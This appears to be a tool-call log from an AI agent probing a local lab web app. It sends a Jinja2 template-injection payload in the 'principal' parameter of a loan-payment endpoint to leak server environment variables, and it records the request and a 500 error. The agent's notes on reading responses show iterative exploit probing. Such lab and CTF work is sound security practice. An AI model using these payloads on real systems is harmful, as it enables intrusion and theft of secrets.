# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-8
- **Identifier**: environ_direct_print_confirm
- **Call ID**: 3JDNcVMy4y9s6gvMAlZB45a2z3O

## Parameters

Parameter generation took **18.08s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "identifier": "environ_direct_print_confirm",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "query-params": "principal={%print('%(environ)s' % request)%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "method": "GET",
    "https": "auto",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "no"
  },
  "call_expectations": "~5s; 400 'not a number' confirms environ dict string retrieved successfully (non-numeric); 500 means %(environ)s % request raises TypeError and environ path is completely dead; 200 means environ somehow numeric (impossible)"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print('%(environ)s' % request)%}&payment=212.47&term=60
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (352 bytes):
GET /total_loan_payments?principal=%7B%25print%28%27%25%28environ%29s%27+%25+request%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 1.173µs, connect: 256.196µs, server: 12.504772ms, total: 13.688422ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] response packet [size:530] saved to /home/djx/yakit-projects/temp/http-response-1699913586.txt
[info] response packet (530 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 05:43:00 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

``````````

## STDERR

(empty)
